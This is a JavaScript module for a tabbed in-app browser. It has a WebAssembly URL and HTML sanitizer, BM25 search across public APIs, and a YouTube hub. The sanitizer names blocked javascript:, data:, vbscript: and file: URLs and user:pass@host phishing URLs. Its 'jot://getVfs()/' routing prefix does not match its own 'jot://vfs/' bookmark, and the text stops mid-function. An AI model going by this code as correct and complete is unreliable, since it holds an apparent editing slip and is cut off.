// Phase 5.1: Extracted Wasm-Shielded Multi-Tab jot Browser Module
// Zero-script reader, jot_browser_shield.wasm sanitizer, Okapi BM25 search, YouTube Hub, GitHub viewer.
'use strict';

(() => {
  const $ = id => typeof document !== "undefined" ? document.getElementById(id) : null;
  const enc = new TextEncoder(), dec = new TextDecoder();

  function create(ctx) {
    const { icUi, getSettings, getVfs, vfsRead, notify, createOrFocusWindow, renderSafeMarkdown, saveVault, getLastVaultInfo } = ctx;
    let webShield = null;
    let browserTabs = [];
    let activeBrowserTabId = 0;
    let browserTabSeq = 0;
    let ytHistory = [];
    let ytSaved = [];
    let ytCorsInvCache = null;
    let browserBookmarks = [
      { title: 'Home', url: 'jot://home' },
      { title: 'YouTube', url: 'https://www.youtube.com' },
      { title: 'Wikipedia', url: 'https://en.wikipedia.org/wiki/WebAssembly' },
      { title: 'GitHub', url: 'https://github.com/WebAssembly/spec' },
      { title: 'Hacker News', url: 'https://news.ycombinator.com' },
      { title: 'OpenStreetMap', url: 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', mode: 'live' },
      { title: 'Local HTML', url: 'jot://vfs/home/Documents/demo.html' },
      { title: 'Shield Lab', url: 'jot://shield' },
    ];

  // ---- 7. Fast & Safe Wasm-Shielded Multi-Tab jot Browser (Phase 4.16C · GitHub Pages Ready) -------------------
  const SHIELD_MAGIC = 5354586449852009521n; // "JOTSHLD1"
  const SHIELD_VERDICT_NAMES = ['SAFE_WEB', 'SAFE_JOT_INTERNAL', 'SAFE_LOCAL_VFS', 'BLOCKED_PROTOCOL', 'BLOCKED_CRED_PHISH'];

  async function ensureWebShield() {
    if (webShield) return webShield;
    const bytes = await fetch('./jot_browser_shield.wasm').then(r => {
      if (!r.ok) throw new Error('HTTP ' + r.status + ' loading jot_browser_shield.wasm');
      return r.arrayBuffer();
    });
    const { instance } = await WebAssembly.instantiate(bytes, {});
    const x = instance.exports;
    const inAt = x['region.In'].value;
    const outAt = x['region.Out'].value;
    const stAt = x['region.Stats'].value;
    const mem = new Uint8Array(x.memory.buffer);
    const dv = new DataView(x.memory.buffer);
    const call = (cmd, len) => BigInt.asUintN(64, x.jot_browser_shield(BigInt(cmd), BigInt(len), inAt, outAt, stAt));
    const stat = k => Number(dv.getBigUint64(stAt + k * 8, true));
    webShield = {
      bytes: bytes.byteLength,
      checkUrl(rawUrl) {
        const b = enc.encode(String(rawUrl || '')).subarray(0, 4096);
        mem.set(b, inAt);
        const t0 = performance.now();
        const v = Number(call(1, b.length));
        const execUs = Math.max(1, Math.round((performance.now() - t0) * 1000));
        const magicOk = dv.getBigUint64(stAt + 8 * 8, true) === SHIELD_MAGIC;
        return {
          verdict: v,
          kind: SHIELD_VERDICT_NAMES[v] || 'UNKNOWN',
          blocked: v === 3 || v === 4,
          reason: v === 3 ? 'Dangerous protocol or control byte blocked (javascript:/data:/vbscript:/file:)'
            : v === 4 ? 'Credential-phishing URL authority (user:pass@host) blocked' : '',
          execUs, magicOk,
        };
      },
      sanitizeHtml(rawHtml) {
        const b = enc.encode(String(rawHtml || '')).subarray(0, 65535);
        mem.set(b, inAt);
        const t0 = performance.now();
        const outLen = Number(call(2, b.length));
        const cleanText = dec.decode(mem.subarray(outAt, outAt + Math.min(65535, outLen))).trim();
        const bytesIn = stat(1), bytesOut = stat(2), scriptsStripped = stat(3), embedsStripped = stat(4), handlersStripped = stat(5), tagsSeen = stat(6);
        const magicOk = dv.getBigUint64(stAt + 8 * 8, true) === SHIELD_MAGIC;
        const titleLen = Number(call(3, b.length));
        const title = titleLen > 0 ? dec.decode(mem.subarray(outAt, outAt + Math.min(255, titleLen))).trim() : '';
        const execUs = Math.max(1, Math.round((performance.now() - t0) * 1000));
        return { title, cleanText, bytesIn, bytesOut, scriptsStripped, embedsStripped, handlersStripped, tagsSeen, execUs, magicOk };
      },
    };
    return webShield;
  }

  function normalizeBrowserInput(raw) {
    const s = String(raw || '').trim();
    if (!s) return { url: 'jot://home', isSearch: false, query: '' };
    if (/^(jot:|getVfs():|javascript:|data:|vbscript:|file:|https?:)/i.test(s) || s.startsWith('/home/')) {
      return { url: s, isSearch: false, query: '' };
    }
    if (/^[a-z0-9-]+(\.[a-z0-9-]+)+(\/.*)?$/i.test(s) && !/\s/.test(s)) {
      return { url: 'https://' + s, isSearch: false, query: '' };
    }
    return { url: 'jot://search?q=' + encodeURIComponent(s), isSearch: true, query: s };
  }

  const BROWSER_NO_IFRAME_HOSTS = new Set(['github.com', 'news.ycombinator.com', 'x.com', 'twitter.com', 'reddit.com', 'www.reddit.com', 'google.com', 'www.google.com', 'www.youtube.com', 'youtube.com']);

  const SITE_DIRECTORY = [
    { keys: ['youtube', 'yt', 'ユーチューブ', '動画'], badge: 'yt', tag: 'VIDEO', title: 'YouTube', desc: 'Watch videos directly in jot Browser (paste any YouTube URL/ID) or search YouTube.', url: 'https://www.youtube.com', extOnly: false },
    { keys: ['github', 'git', 'ギットハブ'], badge: 'gh', tag: 'CODE', title: 'GitHub — WebAssembly/spec', desc: 'Browse public GitHub repositories, source trees & READMEs directly in jot Browser.', url: 'https://github.com/WebAssembly/spec', mode: 'shield' },
    { keys: ['wikipedia', 'wiki', 'ウィキペディア'], badge: 'wiki', tag: 'ENCYCLOPEDIA', title: 'Wikipedia (日本語)', desc: 'Free online encyclopedia — opens directly in Live view with optional Wasm Shield reader.', url: 'https://ja.wikipedia.org/wiki/WebAssembly', mode: 'live' },
    { keys: ['openstreetmap', 'map', '地図', 'マップ'], badge: 'wiki', tag: 'MAP', title: 'OpenStreetMap Live', desc: 'Interactive world map running inside a sandboxed Live frame.', url: 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', mode: 'live' },
    { keys: ['hacker news', 'hn', 'ニュース'], badge: '', tag: 'TECH NEWS', title: 'Hacker News — Top Stories', desc: 'Live tech news feed with zero tracking scripts.', url: 'https://news.ycombinator.com', mode: 'shield' },
    { keys: ['mdn', 'javascript', 'html', 'css', 'wasm', 'webassembly'], badge: 'wiki', tag: 'DOCS', title: 'MDN Web Docs', desc: 'Web technology reference for developers.', url: 'https://developer.mozilla.org/en-US/docs/WebAssembly', mode: 'shield' },
    { keys: ['qiita', 'zenn', '技術記事'], badge: 'gh', tag: 'DEV', title: 'Zenn / Qiita', desc: 'Japanese software engineering articles.', url: 'https://zenn.dev', extOnly: true },
  ];

  function extractYouTubeStartSec(rawUrl) {
    try {
      const u = new URL(rawUrl);
      const t = u.searchParams.get('t') || u.searchParams.get('start') || '';
      if (!t) return 0;
      if (/^\d+$/.test(t)) return Number(t);
      let sec = 0;
      const hm = t.match(/(\d+)h/i), mm = t.match(/(\d+)m/i), sm = t.match(/(\d+)s/i);
      if (hm) sec += Number(hm[1]) * 3600;
      if (mm) sec += Number(mm[1]) * 60;
      if (sm) sec += Number(sm[1]);
      return sec;
    } catch { return 0; }
  }

  // ---- Federated Okapi BM25 + Multi-Signal Search Ranking Engine ----------------------------------------------
  function tokenizeSearchText(str) {
    const norm = String(str || '').normalize('NFKC').toLowerCase();
    const out = [];
    const wordRe = /[a-z0-9_+#.-]+|[\u3040-\u309f\u30a0-\u30ff\u4e00-\u9faf]+/g;
    let m;
    while ((m = wordRe.exec(norm)) !== null) {
      const w = m[0];
      out.push(w);
      // Add CJK bigrams for Japanese/Chinese substring recall
      if (/[\u3040-\u30ff\u4e00-\u9faf]/.test(w) && w.length >= 2) {
        for (let i = 0; i < w.length - 1; i++) out.push(w.slice(i, i + 2));
      }
    }
    return out;
  }

  function canonicalUrlKey(raw) {
    try {
      const u = new URL(raw);
      return (u.hostname.replace(/^www\./, '').toLowerCase() + u.pathname.replace(/\/+$/, '') + u.search).toLowerCase();
    } catch { return String(raw || '').trim().toLowerCase(); }
  }

  function rankSearchResults(query, rawDocs) {
    const qNorm = String(query || '').normalize('NFKC').toLowerCase().trim();
    const qTerms = Array.from(new Set(tokenizeSearchText(qNorm))).filter(t => t.length >= 1);

    // 1. Deduplicate by canonical URL & accumulate multi-source consensus
    const byKey = new Map();
    for (const d of rawDocs) {
      if (!d || !d.url || !/^https?:\/\//i.test(d.url)) continue;
      const key = canonicalUrlKey(d.url);
      const prev = byKey.get(key);
      if (!prev) {
        byKey.set(key, { ...d, sources: new Set([d.source || 'web']) });
      } else {
        prev.sources.add(d.source || 'web');
        if ((d.desc || '').length > (prev.desc || '').length) prev.desc = d.desc;
        if ((d.authority || 0) > (prev.authority || 0)) { prev.authority = d.authority; prev.badge = d.badge || prev.badge; prev.tag = d.tag || prev.tag; }
      }
    }
    const docs = Array.from(byKey.values());
    if (!docs.length) return [];

    // 2. Build field token lists + IDF across candidate corpus (Okapi BM25)
    const N = docs.length;
    const prepared = docs.map(d => {
      let host = '';
      try { host = new URL(d.url).hostname.replace(/^www\./, '').toLowerCase(); } catch {}
      const tToks = tokenizeSearchText(d.title || '');
      const uToks = tokenizeSearchText(host + ' ' + d.url);
      const sToks = tokenizeSearchText(d.desc || '');
      const allSet = new Set([...tToks, ...uToks, ...sToks]);
      return { d, host, tToks, uToks, sToks, allSet };
    });
    const df = new Map();
    for (const t of qTerms) {
      let c = 0;
      for (const p of prepared) if (p.allSet.has(t)) c++;
      df.set(t, c);
    }
    const avgT = Math.max(1, prepared.reduce((a, p) => a + p.tToks.length, 0) / N);
    const avgU = Math.max(1, prepared.reduce((a, p) => a + p.uToks.length, 0) / N);
    const avgS = Math.max(1, prepared.reduce((a, p) => a + p.sToks.length, 0) / N);
    const k1 = 1.2, b = 0.75;
    const bm25Field = (toks, avgLen, term, idf) => {
      let tf = 0;
      for (let i = 0; i < toks.length; i++) if (toks[i] === term) tf++;
      if (!tf) return 0;
      return idf * ((tf * (k1 + 1)) / (tf + k1 * (1 - b + b * (toks.length / avgLen))));
    };

    // 3. Score each candidate: BM25F + exact-phrase/domain boost + authority prior + consensus
    for (const p of prepared) {
      let bm25 = 0;
      for (const t of qTerms) {
        const n_q = df.get(t) || 0;
        const idf = Math.log(1 + (N - n_q + 0.5) / (n_q + 0.5));
        bm25 += 3.0 * bm25Field(p.tToks, avgT, t, idf);
        bm25 += 2.2 * bm25Field(p.uToks, avgU, t, idf);
        bm25 += 1.0 * bm25Field(p.sToks, avgS, t, idf);
      }
      const titleLow = (p.d.title || '').normalize('NFKC').toLowerCase();
      if (qNorm && titleLow === qNorm) bm25 *= 1.85;
      else if (qNorm && titleLow.includes(qNorm)) bm25 *= 1.35;
      if (qNorm && p.host && (p.host === qNorm + '.com' || p.host.startsWith(qNorm + '.'))) bm25 += 5.5;
      const consensus = (p.d.sources.size - 1) * 1.6;
      const prior = Number(p.d.authority || 0);
      p.d.score = Number((bm25 + consensus + prior).toFixed(2));
      p.d.domain = p.host;
    }
    docs.sort((a, b) => b.score - a.score);
    return docs.slice(0, 14);
  }

  const webSearchCache = new Map(); // q -> { ts, items }
  const ytSearchCache = new Map();  // q -> { ts, videos }

  async function fetchWikidataOfficialSites(q, lang) {
    try {
      const sUrl = 'https://www.wikidata.org/w/api.php?action=wbsearchentities&origin=*&format=json&limit=3&language=' + lang + '&uselang=' + lang + '&search=' + encodeURIComponent(q);
      const sData = await fetchWithTimeout(sUrl, 1600).then(r => r.ok ? r.json() : null);
      const hits = (sData && Array.isArray(sData.search)) ? sData.search : [];
      if (!hits.length) return [];
      const ids = hits.map(h => h.id).join('|');
      const eUrl = 'https://www.wikidata.org/w/api.php?action=wbgetentities&origin=*&format=json&props=claims|labels|descriptions&languages=' + lang + '|en&ids=' + encodeURIComponent(ids);
      const eData = await fetchWithTimeout(eUrl, 1600).then(r => r.ok ? r.json() : null);
      const ents = (eData && eData.entities) || {};
      const out = [];
      for (const h of hits) {
        const ent = ents[h.id];
        const p856 = ent && ent.claims && ent.claims.P856;
        const officialUrl = p856 && p856[0] && p856[0].mainsnak && p856[0].mainsnak.datavalue && p856[0].mainsnak.datavalue.value;
        if (officialUrl && /^https?:\/\//i.test(officialUrl)) {
          const isYt = /youtube\.com/i.test(officialUrl);
          out.push({
            source: 'wikidata',
            badge: isYt ? 'yt' : '',
            tag: isYt ? 'OFFICIAL · VIDEO' : 'OFFICIAL SITE',
            title: h.label || q,
            desc: h.description || ('Official website for ' + (h.label || q)),
            url: officialUrl,
            authority: 7.5,
          });
        }
      }
      return out;
    } catch { return []; }
  }

  function renderHighlightedSnippet(parent, text, query) {
    const terms = Array.from(new Set(tokenizeSearchText(query))).filter(t => t.length >= 2).slice(0, 6);
    const s = String(text || '');
    if (!terms.length || !s) { parent.textContent = s; return; }
    const esc = terms.map(t => t.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).sort((a, b) => b.length - a.length);
    const re = new RegExp('(' + esc.join('|') + ')', 'ig');
    let last = 0, m;
    while ((m = re.exec(s)) !== null) {
      if (m.index > last) parent.appendChild(document.createTextNode(s.slice(last, m.index)));
      const mk = document.createElement('mark'); mk.textContent = m[0]; parent.appendChild(mk);
      last = re.lastIndex;
    }
    if (last < s.length) parent.appendChild(document.createTextNode(s.slice(last)));
  }

  const YT_CATEGORIES = [
    { id: 'featured', label: 'Featured', q: 'WebAssembly demo' },
    { id: 'music',    label: 'Music & Lo-Fi', q: 'lofi hip hop beats' },
    { id: 'jp',       label: '日本語 / JP', q: 'ゲーム開発 プログラミング' },
    { id: 'gamedev',  label: 'Game Dev & 3D', q: 'indie game engine 3d' },
    { id: 'systems',  label: 'Systems & OS', q: 'operating system from scratch' },
    { id: 'history',  label: '⏱ History', q: '' },
    { id: 'saved',    label: '★ Saved', q: '' },
  ];

  function formatYtDuration(sec) {
    const n = Number(sec);
    if (!Number.isFinite(n) || n <= 0) return '';
    const h = Math.floor(n / 3600), m = Math.floor((n % 3600) / 60), s = Math.floor(n % 60);
    return h > 0 ? (h + ':' + String(m).padStart(2, '0') + ':' + String(s).padStart(2, '0')) : (m + ':' + String(s).padStart(2, '0'));
  }

  function formatYtViews(views) {
    const n = Number(views);
    if (!Number.isFinite(n) || n <= 0) return '';
    if (n >= 1000000) return (n / 1000000).toFixed(1).replace(/\.0$/, '') + 'M views';
    if (n >= 1000) return Math.round(n / 1000) + 'K views';
    return n + ' views';
  }

  async function fetchWithTimeout(url, ms = 5500) {
    const ac = new AbortController();
    const timer = setTimeout(() => ac.abort(), ms);
    try { return await fetch(url, { signal: ac.signal }); }
    finally { clearTimeout(timer); }
  }

  async function discoverInvidiousCorsInstances() {
    if (Array.isArray(ytCorsInvCache)) return ytCorsInvCache;
    const seeds = ['https://yt.chocolatemoo53.com'];
    try {
      const r = await fetchWithTimeout('https://api.invidious.io/instances.json?sort_by=health', 4000);
      if (r.ok) {
        const list = await r.json();
        if (Array.isArray(list)) {
          for (const row of list) {
            const meta = row && row[1];
            if (meta && meta.api && meta.cors && typeof meta.uri === 'string' && meta.uri.startsWith('https://')) {
              const uri = meta.uri.replace(/\/+$/, '');
              if (!seeds.includes(uri)) seeds.push(uri);
            }
          }
        }
      }
    } catch {}
    ytCorsInvCache = seeds.slice(0, 4);
    return ytCorsInvCache;
  }

  async function resolveYouTubeMeta(videoId) {
    try {
      const r = await fetch('https://noembed.com/embed?url=' + encodeURIComponent('https://www.youtube.com/watch?v=' + videoId));
      if (!r.ok) return null;
      const d = await r.json();
      if (d && d.title) return { id: videoId, title: d.title, author: d.author_name || 'YouTube' };
    } catch {}
    return null;
  }

  function recordYtHistory(video) {
    if (!video || !video.id) return;
    ytHistory = [{ id: video.id, title: video.title || ('YouTube · ' + video.id), author: video.author || 'YouTube', duration: video.duration || '', ts: Date.now() }, ...ytHistory.filter(v => v.id !== video.id)].slice(0, 24);
    if (getLastVaultInfo().verified) saveVault(true).catch(() => {});
  }

  async function searchYouTubeVideos(query) {
    const q = String(query || '').trim();
    if (!q) return [];
    const cacheKey = q.toLowerCase();
    const cached = ytSearchCache.get(cacheKey);
    if (cached && (Date.now() - cached.ts) < 300000) return cached.videos;

    let apiKey = '';
    try { apiKey = (sessionStorage.getItem('jot_os_yt_api_key') || '').trim(); } catch {}
    // 1. Optional BYOK YouTube Data API v3
    if (apiKey) {
      try {
        const u = 'https://www.googleapis.com/youtube/v3/search?part=snippet&type=video&maxResults=20&q=' + encodeURIComponent(q) + '&key=' + encodeURIComponent(apiKey);
        const r = await fetchWithTimeout(u, 4500);
        if (r.ok) {
          const d = await r.json();
          if (Array.isArray(d.items) && d.items.length) {
            const vids = d.items.map(it => ({
              id: it.id && it.id.videoId,
              title: (it.snippet && it.snippet.title) || 'Video',
              author: (it.snippet && it.snippet.channelTitle) || 'YouTube',
              duration: '',
              meta: 'YouTube Data API',
            })).filter(v => v.id);
            ytSearchCache.set(cacheKey, { ts: Date.now(), videos: vids });
            return vids;
          }
        }
      } catch {}
    }

    // 2. Parallel Race: Piped CORS + Invidious CORS (whichever responds first with real videos wins!)
    const fetchPiped = async () => {
      const r = await fetchWithTimeout('https://api.piped.private.coffee/search?q=' + encodeURIComponent(q) + '&filter=videos', 3800);
      if (!r.ok) throw new Error('piped ' + r.status);
      const d = await r.json();
      const items = Array.isArray(d && d.items) ? d.items : [];
      const seen = new Set(), out = [];
      for (const it of items) {
        const rawUrl = String(it.url || '');
        const m = rawUrl.match(/[?&]v=([a-zA-Z0-9_-]{11})/) || rawUrl.match(/\/([a-zA-Z0-9_-]{11})(?:$|[/?])/);
        const vid = m ? m[1] : '';
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid, title: it.title || ('YouTube · ' + vid),
          author: [it.uploaderName || 'YouTube', formatYtViews(it.views), it.uploadedDate || ''].filter(Boolean).join(' · '),
          duration: formatYtDuration(it.duration), meta: 'YouTube Live',
        });
        if (out.length >= 20) break;
      }
      if (!out.length) throw new Error('piped empty');
      return out;
    };

    const fetchInvidious = async base => {
      const r = await fetchWithTimeout(base + '/api/v1/search?q=' + encodeURIComponent(q) + '&type=video', 3800);
      if (!r.ok) throw new Error('inv ' + r.status);
      const items = await r.json();
      if (!Array.isArray(items) || !items.length) throw new Error('inv empty');
      const seen = new Set(), out = [];
      for (const it of items) {
        const vid = it && typeof it.videoId === 'string' ? it.videoId : '';
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid, title: it.title || ('YouTube · ' + vid),
          author: [it.author || 'YouTube', formatYtViews(it.viewCount), it.publishedText || ''].filter(Boolean).join(' · '),
          duration: formatYtDuration(it.lengthSeconds), meta: 'YouTube Live',
        });
        if (out.length >= 20) break;
      }
      if (!out.length) throw new Error('inv empty');
      return out;
    };

    try {
      const winner = await Promise.any([fetchPiped(), fetchInvidious('https://yt.chocolatemoo53.com')]);
      ytSearchCache.set(cacheKey, { ts: Date.now(), videos: winner });
      return winner;
    } catch {}

    // 3. Resilient fallback via HN Algolia curated YouTube links
    try {
      const u = 'https://hn.algolia.com/api/v1/search?hitsPerPage=30&query=' + encodeURIComponent('youtube.com/watch ' + q);
      const d = await fetchWithTimeout(u, 3000).then(r => r.ok ? r.json() : null);
      const seen = new Set(), out = [];
      for (const h of ((d && d.hits) || [])) {
        const vid = extractYouTubeId(h.url || '');
        if (!vid || seen.has(vid)) continue;
        seen.add(vid);
        out.push({
          id: vid, title: h.title || ('YouTube · ' + vid),
          author: (h.points || 0) + ' pts · HN Curated', duration: '', meta: (h.num_comments || 0) + ' comments',
        });
        if (out.length >= 16) break;
      }
      if (out.length) ytSearchCache.set(cacheKey, { ts: Date.now(), videos: out });
      return out;
    } catch { return []; }
  }

  function extractYouTubeId(rawUrl) {
    try {
      const u = new URL(rawUrl);
      const h = u.hostname.replace(/^www\./, '').toLowerCase();
      if (h === 'youtu.be') return u.pathname.slice(1).split('/')[0] || '';
      if (h === 'youtube.com' || h === 'm.youtube.com' || h === 'youtube-nocookie.com') {
        if (u.pathname === '/watch') return u.searchParams.get('v') || '';
        const m = u.pathname.match(/^\/(embed|shorts|live)\/([a-zA-Z0-9_-]{6,})/);
        if (m) return m[2];
      }
    } catch {}
    return '';
  }

  function cleanShieldMarkdown(text) {
    return String(text || '')
      .replace(/\r\n/g, '\n')
      .split('\n')
      .map(l => l.trimEnd())
      .filter(l => !/^[-•]\s*$/.test(l.trim()))
      .join('\n')
      .replace(/\n{3,}/g, '\n\n')
      .trim();
  }

  function defaultModeForUrl(url) {
    if (!url || url.startsWith('jot://') || url.startsWith('/home/')) return 'shield';
    if (extractYouTubeId(url)) return 'live';
    if (getSettings().browserStrictShield) return 'shield';
    try {
      const h = new URL(url).hostname.toLowerCase();
      if (BROWSER_NO_IFRAME_HOSTS.has(h)) return 'shield';
      return 'live';
    } catch {
      return 'shield';
    }
  }

  function createBrowserTab(url = 'jot://home', mode = '') {
    const tab = {
      id: ++browserTabSeq,
      url,
      mode: mode || defaultModeForUrl(url),
      title: url === 'jot://home' ? 'Start Page' : url,
      icon: '🌐',
      history: [],
      histIdx: -1,
      loading: false,
      shieldStat: null,
      content: null,
    };
    browserTabs.push(tab);
    activeBrowserTabId = tab.id;
    return tab;
  }

  function activeBrowserTab() {
    return browserTabs.find(t => t.id === activeBrowserTabId) || browserTabs[0] || null;
  }

  async function navigateBrowserTab(tab, rawInput, pushHist = true, forceMode = '') {
    if (!tab) return;
    const norm = normalizeBrowserInput(rawInput);
    const url = norm.url;
    tab.url = url;
    tab.mode = forceMode || defaultModeForUrl(url);
    if (pushHist) {
      tab.history = tab.history.slice(0, tab.histIdx + 1);
      tab.history.push(url);
      tab.histIdx = tab.history.length - 1;
    }
    tab.loading = true;
    renderBrowserChrome();

    let shield = null;
    try { shield = await ensureWebShield(); } catch (e) {
      tab.loading = false;
      tab.content = { kind: 'error', title: 'Web Shield unavailable', message: e.message };
      renderBrowserWindow();
      return;
    }

    const policy = shield.checkUrl(url);
    if (policy.blocked) {
      tab.loading = false;
      tab.icon = '🛑';
      tab.title = 'Blocked by Shield';
      tab.shieldStat = { blocked: true, text: '🛑 BLOCKED · ' + policy.kind + ' · ' + policy.execUs + ' us' };
      tab.content = { kind: 'blocked', url, policy };
      renderBrowserWindow();
      return;
    }

    if (url === 'jot://home') {
      tab.loading = false;
      tab.icon = '⌂';
      tab.title = 'Start Page';
      tab.shieldStat = { blocked: false, text: '🛡 Shield Active · ' + shield.bytes + ' B · ' + policy.execUs + ' us' };
      tab.content = { kind: 'home' };
      renderBrowserWindow();
      return;
    }
    if (url === 'jot://shield') {
      tab.loading = false;
      tab.icon = '🛡';
      tab.title = 'Wasm Shield Lab';
      tab.shieldStat = { blocked: false, text: '🛡 JOT-WASM-CERT/1 · zero_alloc' };
      tab.content = { kind: 'shield_lab' };
      renderBrowserWindow();
      return;
    }
    if (url.startsWith('jot://getVfs()/') || url.startsWith('/home/')) {
      const vpath = url.startsWith('jot://getVfs()/') ? '/' + url.slice('jot://getVfs()/'.length).replace(/^\/+/, '') : url;
      const raw = vfsRead(vpath);
      tab.loading = false;
      if (raw === null) {
        tab.icon = '⚠';
        tab.title = 'Not found';
        tab.content = { kind: 'error', title: 'Local file not found', message: vpath };
      } else if (/\.html?$/i.test(vpath)) {
        const res = shield.sanitizeHtml(raw);
        tab.icon = '📄';
        tab.title = res.title || vpath.split('/').pop();
        tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scripts stripped · ' + res.execUs + ' us' };
        tab.content = { kind: tab.mode === 'live' ? 'local_live' : 'reader', url, vpath, rawHtml: raw, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
      } else {
        tab.icon = '▤';
        tab.title = vpath.split('/').pop();
        tab.shieldStat = { blocked: false, text: '🛡 Local VFS · ' + policy.execUs + ' us' };
        tab.content = { kind: 'reader', url, vpath, title: tab.title, text: raw, stats: { bytesIn: raw.length, bytesOut: raw.length, scriptsStripped: 0, embedsStripped: 0, handlersStripped: 0, tagsSeen: 0, execUs: policy.execUs } };
      }
      renderBrowserWindow();
      return;
    }
    if (url.startsWith('jot://search?q=')) {
      const q = decodeURIComponent(url.slice('jot://search?q='.length));
      const ql = q.toLowerCase();
      tab.icon = '🔍';
      tab.title = 'Search: ' + q;
      const lang = /[\u3040-\u30ff\u4e00-\u9faf]/.test(q) ? 'ja' : 'en';
      const cKey = lang + ':' + ql;
      const hitCache = webSearchCache.get(cKey);
      if (hitCache && (Date.now() - hitCache.ts) < 300000) {
        tab.loading = false;
        tab.shieldStat = { blocked: false, text: '🛡 BM25 Instant Cache · ' + hitCache.items.length + ' ranked · 0 scripts' };
        tab.content = { kind: 'search', query: q, lang, items: hitCache.items };
        renderBrowserWindow();
        return;
      }

      const tStart = performance.now();
      const rawDocs = [];
      for (const s of SITE_DIRECTORY) {
        if (s.keys.some(k => ql.includes(k) || k.includes(ql))) {
          rawDocs.push({ source: 'dir', badge: s.badge, tag: s.tag, title: s.title, desc: s.desc, url: s.url, mode: s.mode || '', extOnly: !!s.extOnly, authority: 6.0 });
        }
      }
      let remaining = 5;
      const pushAndRender = () => {
        if (tab.url !== url) return;
        const ranked = rankSearchResults(q, rawDocs);
        const ms = Math.round(performance.now() - tStart);
        tab.loading = remaining > 0;
        tab.shieldStat = { blocked: false, text: (remaining > 0 ? '⏳ ' : '🛡 ') + 'BM25 · ' + ranked.length + ' results · ' + ms + ' ms · 0 scripts' };
        tab.content = { kind: 'search', query: q, lang, items: ranked };
        if (remaining === 0 && ranked.length) webSearchCache.set(cKey, { ts: Date.now(), items: ranked });
        if (activeBrowserTabId === tab.id) renderBrowserWindow();
      };
      // Render directory / instant frame at 0 ms so user never sees a blank wait!
      pushAndRender();

      const runSrc = (promise, onData) => promise.then(d => { if (d) onData(d); }).catch(() => {}).finally(() => { remaining--; pushAndRender(); });

      // Stream each source progressively with tight AbortController timeouts (2.0-2.4s max!)
      runSrc(
        fetchWithTimeout('https://' + lang + '.wikipedia.org/w/api.php?action=query&list=search&srlimit=6&format=json&origin=*&srsearch=' + encodeURIComponent(q), 2200).then(r => r.ok ? r.json() : null),
        wikiRes => {
          if (wikiRes && wikiRes.query && Array.isArray(wikiRes.query.search)) {
            for (const w of wikiRes.query.search) {
              const snip = String(w.snippet || '').replace(/<[^>]+>/g, '').replace(/&quot;/g, '"').replace(/&amp;/g, '&');
              rawDocs.push({
                source: 'wiki', badge: 'wiki', tag: 'WIKIPEDIA', title: w.title,
                desc: snip ? (snip + '…') : 'Wikipedia article',
                url: 'https://' + lang + '.wikipedia.org/wiki/' + encodeURIComponent(w.title.replace(/ /g, '_')),
                mode: 'live', authority: 1.4,
              });
            }
          }
        }
      );
      runSrc(
        fetchWithTimeout('https://hn.algolia.com/api/v1/search?hitsPerPage=6&query=' + encodeURIComponent(q), 2000).then(r => r.ok ? r.json() : null),
        hnRes => {
          if (hnRes && Array.isArray(hnRes.hits)) {
            for (const h of hnRes.hits) {
              if (!h.url || !h.title) continue;
              const pts = h.points || 0;
              rawDocs.push({
                source: 'hn', badge: '', tag: 'WEB · ' + pts + ' PTS', title: h.title,
                desc: 'Web article · ' + pts + ' points · ' + (h.num_comments || 0) + ' comments',
                url: h.url, authority: Math.min(3.5, Math.log1p(pts) * 0.45),
              });
            }
          }
        }
      );
      runSrc(
        fetchWikidataOfficialSites(q, lang),
        wdOfficial => { for (const o of wdOfficial) rawDocs.push(o); }
      );
      runSrc(
        fetchWithTimeout('https://api.github.com/search/repositories?q=' + encodeURIComponent(q) + '&per_page=5', 2400).then(r => r.ok ? r.json() : null),
        ghRes => {
          if (ghRes && Array.isArray(ghRes.items)) {
            for (const repo of ghRes.items) {
              const stars = repo.stargazers_count || 0;
              rawDocs.push({
                source: 'github', badge: 'gh', tag: 'GITHUB ★' + stars, title: repo.full_name,
                desc: (repo.description || 'GitHub Repository') + (repo.language ? ' · ' + repo.language : ''),
                url: repo.html_url, mode: 'shield', authority: Math.min(4.2, Math.log1p(stars) * 0.35),
              });
            }
          }
        }
      );
      runSrc(
        fetchWithTimeout('https://api.duckduckgo.com/?q=' + encodeURIComponent(q) + '&format=json&no_html=1&skip_disambig=1', 1800).then(r => r.ok ? r.json() : null),
        ddgRes => {
          if (ddgRes && ddgRes.AbstractURL && ddgRes.AbstractText) {
            rawDocs.push({ source: 'ddg', badge: '', tag: 'INSTANT', title: ddgRes.Heading || q, desc: ddgRes.AbstractText.slice(0, 240), url: ddgRes.AbstractURL, authority: 2.5 });
          }
        }
      );
      return;
    }

    // Special rich handling for YouTube & GitHub regardless of Live/Shield toggle (avoids X-Frame-Options: DENY!)
    let uObj = null;
    try { uObj = new URL(url); } catch {}
    const ytId = extractYouTubeId(url);
    if (ytId) {
      const startSec = extractYouTubeStartSec(url);
      const meta = await resolveYouTubeMeta(ytId);
      const video = { id: ytId, title: (meta && meta.title) || ('YouTube · ' + ytId), author: (meta && meta.author) || 'YouTube', startSec };
      recordYtHistory(video);
      const related = await searchYouTubeVideos((meta && meta.title) ? meta.title.split(/\s+/).slice(0, 3).join(' ') : 'webassembly');
      tab.loading = false;
      tab.mode = 'live';
      tab.icon = '▶';
      tab.title = video.title;
      tab.shieldStat = { blocked: false, text: '▶ YouTube Player' + (startSec > 0 ? (' @' + startSec + 's') : '') + ' · URL verified' };
      tab.content = { kind: 'youtube_portal', url, activeVideo: video, activeCat: 'featured', query: '', videos: related };
      renderBrowserWindow();
      return;
    }
    if (uObj && (uObj.hostname === 'www.youtube.com' || uObj.hostname === 'youtube.com')) {
      const qParam = uObj.searchParams.get('search_query') || '';
      const videos = await searchYouTubeVideos(qParam || YT_CATEGORIES[0].q);
      tab.loading = false;
      tab.mode = 'shield';
      tab.icon = '▶';
      tab.title = qParam ? ('YouTube: ' + qParam) : 'YouTube';
      tab.shieldStat = { blocked: false, text: '▶ YouTube Hub · ' + videos.length + ' videos · 0 scripts' };
